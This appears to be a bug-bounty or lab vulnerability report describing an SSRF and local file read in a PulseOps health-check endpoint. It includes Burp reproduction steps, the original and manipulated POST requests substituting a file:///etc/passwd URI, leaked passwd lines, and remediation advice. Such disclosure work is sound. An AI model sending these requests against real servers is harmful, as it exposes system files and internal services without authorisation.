## Title
PulseOps - Server-Side Request Forgery (SSRF) and Local File Read via Health Check Endpoint

## Description
**Affected URL:** [https://scanner.pwnedbox.site/](https://scanner.pwnedbox.site/)

A Server-Side Request Forgery (SSRF) vulnerability exists in the **Run Health Check** feature on `scanner.pwnedbox.site`. When a user submits a `POST /` request with `health_check=1`, the backend probes the user-supplied `url` parameter and renders the raw response body inside the **Result** panel. Because the server fails to restrict non-HTTP URI schemes or block internal targets, an attacker can supply a local file URI to read sensitive files directly from the server filesystem.

## Steps to Reproduce
1. Navigate to `[https://scanner.pwnedbox.site/](https://scanner.pwnedbox.site/)` and open the **Services** section.
2. Under **Run Health Check**, enter a target URL (e.g., `[https://service.internal:8080/health](https://service.internal:8080/health)`), click **Check Now**, and intercept the `POST /` request in Burp Suite.
3. Send the request to Burp Repeater and replace the `url` parameter value with a local file URI (`url=<local_file_uri>&health_check=1`).
4. Send the modified request and inspect the HTTP response body (or rendered output) to view local system file contents under **Result**.

## POC (Proof of Concept)
**Target Endpoint:** `[https://scanner.pwnedbox.site/](https://scanner.pwnedbox.site/)`

**Original HTTP Request:**
```http
POST / HTTP/2
Host: scanner.pwnedbox.site
Cookie: PHPSESSID=a097d480040ae201d18aeaa9cbf14991
Content-Type: application/x-www-form-urlencoded
Content-Length: 65

url=https%3A%2F%2Fservice.internal%3A8080%2Fhealth&health_check=1
```

**Manipulated HTTP Request:**
```http
POST / HTTP/2
Host: scanner.pwnedbox.site
Cookie: PHPSESSID=a097d480040ae201d18aeaa9cbf14991
Content-Type: application/x-www-form-urlencoded
Content-Length: 37

url=<local_file_uri>&health_check=1
```

**HTTP Response Snippet:**
```html
<div class="raw-panel">
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
</div>
```

**Visual Evidence:**
- PulseOps **Services** dashboard (`scanner.pwnedbox.site`) submitting an internal health check URL via Burp Repeater.
  <img width="1896" height="801" alt="image" src="https://github.com/user-attachments/assets/24d23ab7-dacd-499e-93ea-342737b186d7" /><br><br>

- Modified `POST /` request substituting `url` with a local file URI (`file:///etc/passwd`) and returning system account entries inside `<div class="raw-panel">`.
  <img width="1822" height="730" alt="image" src="https://github.com/user-attachments/assets/68827f29-d5b3-4b9c-b841-f5a628ca7497" /><br><br>

- Rendered health check interface confirming `/etc/passwd` output displayed under **Result** (`1.2ms`).
  <img width="912" height="726" alt="image" src="https://github.com/user-attachments/assets/3b7e4c77-961e-4246-a454-0e9469ab265e" /><br>

## Impact
Because the backend processes arbitrary URI schemes and returns raw response bodies:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive server files, including system user lists, application source code, and configuration secrets.
- **Internal Infrastructure Mapping:** Attackers can probe internal cluster endpoints (`payments-api.internal`, `auth-service.internal`, `legacy-db.internal`) and query internal metadata services.

## Remediation
1. **Restrict URI Schemes & Destinations:** Configure the HTTP client (`CURLOPT_PROTOCOLS` and `CURLOPT_REDIR_PROTOCOLS`) to permit only `http://` and `https://`, and block requests resolving to loopback, link-local, or private internal IP ranges.
2. **Use Predefined Service Identifiers:** Replace arbitrary user-supplied URLs in the health check endpoint with an allowlist of registered service IDs mapped server-side, and avoid returning raw response bodies in the UI.
````
